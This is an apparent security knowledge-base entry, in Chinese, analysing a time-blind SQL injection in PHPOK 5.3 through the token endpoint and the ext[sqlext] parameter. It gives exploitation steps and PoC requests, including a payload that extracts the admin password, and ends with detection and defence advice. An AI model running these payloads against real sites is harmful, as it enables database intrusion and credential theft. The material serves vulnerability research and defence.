---
id: web-php-framework-phpok53-front-sqlext-token-where-injection
title: PHPOK 5.3 前台 sqlext 注入：token 换合法调用标识后 ext[sqlext] 特判反转义引号，经 phpok 动态调用拼进 WHERE 时间盲注
type: scenario
domain: web
path: web/php/framework
technique: phpok-front-sqlext-token-where-injection
tags:
- php
- phpok
- cms
- sqli
- token
- sqlext
- where
- time-blind
- front-end
cve: []
severity: high
confidence: high
affected_versions: PHPOK 5.3
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1240
  verified_at: '2026-12-14T10:07:28+08:00'
  notes: 已对照原文与 7 张图核对：get()/format(safe) 把 \ " ' < > 实体化、phpok_f 对 ext 键 sqlext 用 str_replace 反转义 &#39;/&quot;/&apos;/&#34; 恢复引号、token_f 以 api_code 加密 id、phpok() 按 phpok 表 identifier 取记录并动态调用 type_id 对应 _arclist、_arc_condition 拼接 AND sqlext、arc_count 拼 WHERE 后经 db->count/get_one/query/mysqli_query 执行，与图 02/03/07 调试栈及变量一致；图 01 确认 m_picplayer 等 identifier/type_id，图 04 为后台 API 验证串，图 05 token 返回，图 06 ext[sqlext]=sleep(5)%23 响应 1,413 字节/5,055ms。affected_versions 由 worker 标注规范为 PHPOK 5.3。未验证点：token 值为本地环境生成、原文为本地复现，未对公网实例复测。dedup 与同产品 sort ORDER BY 卡为 related（不同入口与 sink），保留。
url: /docs/web/php/framework/web-php-framework-phpok53-front-sqlext-token-where-injection/
draft: false
kb_aliases:
- PHPOK sqlext 注入
- phpok_f ext sqlext
- sqlext 变量转义取消
- token 换注入
- _arc_condition 注入
- phpok 前台 SQL 注入
---

## 一句话结论

PHPOK 5.3 前台 `api.php?c=index&f=phpok` 接口先用 `f=token` 端点换取合法调用标识的加密 token，再把 `ext[sqlext]` 参数拼进 `_arc_condition` 的 `AND <sqlext>`；全局 `get()/format('safe')` 本会把 `\ " ' < >` 实体编码，但 `sqlext` 键被特判把 `&#39;`/`&quot;` 等反转义回引号，于是可注入含引号的 SQL，经 `arc_count → db->count → get_one → query → mysqli_query` 执行，用 `sleep()` 做时间盲注。

## 原理

- **统一参数入口与转义**：`framework/init.php#get()` 对 `$_POST/$_GET/$_COOKIE` 取值后先 `_addslashes`，再 `format($val,$type)`；默认 `safe` 分支把 `\ " ' < >` 替换为 HTML 实体（`&#92; &#39; &quot; &lt; &gt;`）并 `addslashes`，看起来能挡住引号注入。
- **sqlext 的特判反转义**：`framework/api/index_control.php#phpok_f()` 中，`$ext = $this->get('ext')` 为数组，遍历时对键名 `sqlext` 的值执行 `str_replace(array('&#39;','&quot;','&apos;','&#34;'), array("'",'"',"'",'"'), $value)`，把实体还原成引号，再放入 `$param`。这是整条链能注入的根因：其他参数被实体化，唯独 `sqlext` 在进入 SQL 前恢复了引号。
- **token 与调用标识**：`$token = $this->get('token')`，用站点 `api_code` 解密得到 `$id`；`$this->call->phpok($id,$param)` 中 `$rs['site']`（即 `ext[site]`）可控，`load_phpoklist($id,$site)` 从 phpok 表按 identifier 查出调用记录，`$func = '_'.$call_rs['type_id']` 后动态调用 `_arclist/_arc/_catelist/_project`（默认数据里 type_id 为 arclist/arc/catelist/project 四类）。
- **sink**：`framework/phpok_call.php#_arclist()` 调 `_arc_condition()`，其中 `if($rs['sqlext']){ $condition .= " AND ".$rs['sqlext']; }`；条件传入 `framework/model/list.php#arc_count()`，拼接 `" WHERE ".$condition` 后交 `$this->db->count($sql)` → `get_one` → `query` → `mysqli_query`，全程无参数化。
- **token 获取**：`framework/api/index_control.php#token_f()` 接收 `id`（`system` 格式），查 phpok 表确认 identifier 存在且启用后，用 `token->encode(array('id'=>$id,...))` 返回加密 token；需要后台配置过 API 验证串（`site['api_code']`），原文提示未开启时也可构造 CSRF PoC 让有权限者代为生成。
- **为什么按行数/延时验证**：`sleep()` 放在 `AND` 条件后，数据库对每行求值（或至少执行一次），响应延时直接反映注入是否生效；原文 `ext[sqlext]=sleep(5)%23` 实测约 5 秒（1,413 字节响应 / 5,055 ms），调试栈中可见 `... ext.picmobile != '' AND sleep(3)#`。

## 触发条件

- 目标为 PHPOK 5.3（原文发布时最新版），`api.php` 前台可达，站点已配置 API 验证串（`api_code`）或可借 CSRF 获取 token。
- phpok 表中存在已启用、identifier 已知的调用记录（如 `m_picplayer`），其 `type_id` 为会拼接 `sqlext` 的 `arclist` 等类型。
- 目标为 MySQL/MariaDB，`sqlext` 键未被 WAF 额外拦截。
- 无需登录；`ext[site]` 可指定站点，`ext[sqlext]` 携带注入表达式。

## 利用步骤

1. 枚举/猜测调用标识：`GET /api.php?c=index&f=token&id=m_picplayer`，返回加密 token（identifier 不存在或未启用会报错，可换其他标识）。
2. 带 token 请求：`GET /api.php?c=index&f=phpok&token=<token>&ext[site]=1&ext[sqlext]=sleep(5)%23`，确认响应延迟约 5 秒。
3. 构造盲注：把 `sqlext` 换成 `if((<条件>),sleep(3),0)%23` 或含引号的子查询/报错表达式（sqlext 已被反转义，可直接使用单双引号），按延时或报错差异逐字符提取数据。
4. 也可尝试 `extractvalue`/`updatexml` 等报错函数把数据带入错误回显，缩短提取时间。

## PoC

```http
GET /api.php?c=index&f=token&id=m_picplayer HTTP/1.1
Host: target
```

```http
GET /api.php?c=index&f=phpok&token=6318fdtC3WRpOzYNzKVNw78PFa9OhFea5pp3%2FuZ4U3T67a%2FF47WhJ0lr856V7yomOcG0u8%2FUJpIwKKOwJAKspTSWN%2B5ljVNWR5978g7HHoG14M&ext[sqlext]=sleep(5)%23&ext[site]=1 HTTP/1.1
Host: target
```

- 实测响应约 5 秒（1,413 字节 / 5,055 ms）；调试中拼接后的 SQL 形如：
  `SELECT count(l.id) FROM qinggan_list l JOIN qinggan_list_21 ext ON(...) WHERE l.site_id='1' AND l.hidden=0 AND l.project_id=41 AND l.status=1 AND l.parent_id=0 AND ext.picmobile != '' AND sleep(3)#`
- 盲注变体：`ext[sqlext]=if((select ascii(substr((select password from qinggan_admin limit 1),1,1)))>100,sleep(3),0)%23`。

## 变体与关联

- 关联 [[web-php-framework-phpok53-front-sort-orderby-time-blind-sqli]]：同产品 5.3 的另一条前台注入（`project/index` 的 `sort` 直达 ORDER BY），入口与 sink 不同，本卡为 `index/phpok` 的 `sqlext` 拼 WHERE。
- 变体：`_arc`/`_catelist`/`_project` 等其他 type_id 的函数若同样消费 `sqlext`/条件串，可复用同一注入参数；`ext[site]` 可控说明多站点场景可切换目标库。
- 关联 [[web-php-deserialization-phpok-api-code-csrf-token-forgery-cache-destruct-webshell]]：同产品 API 层其他问题（token/code 伪造与缓存），可组合利用。

## 检测与防御

- 检测：请求 `ext[sqlext]` 参数携带 SQL 表达式（sleep/if/子查询/引号）；`api.php?c=index&f=phpok` 响应耗时异常；SQL 日志中 WHERE 条件尾部出现函数调用或 `#` 注释。
- 防御：删除 `sqlext` 反转义特判，禁止把调用配置中的自由 SQL 片段拼入查询；对 `ext` 的键做白名单（只允许 site 等已知键）；SQL 条件改用参数化或结构化条件构建器；升级到修复版本。
- 审计：搜索 `str_replace(array('&#39;'...` 一类"反转义"代码，以及所有 `$condition .= " AND ".$rs[...]` 的拼接点，回溯配置是否可由前台/低权限写入。
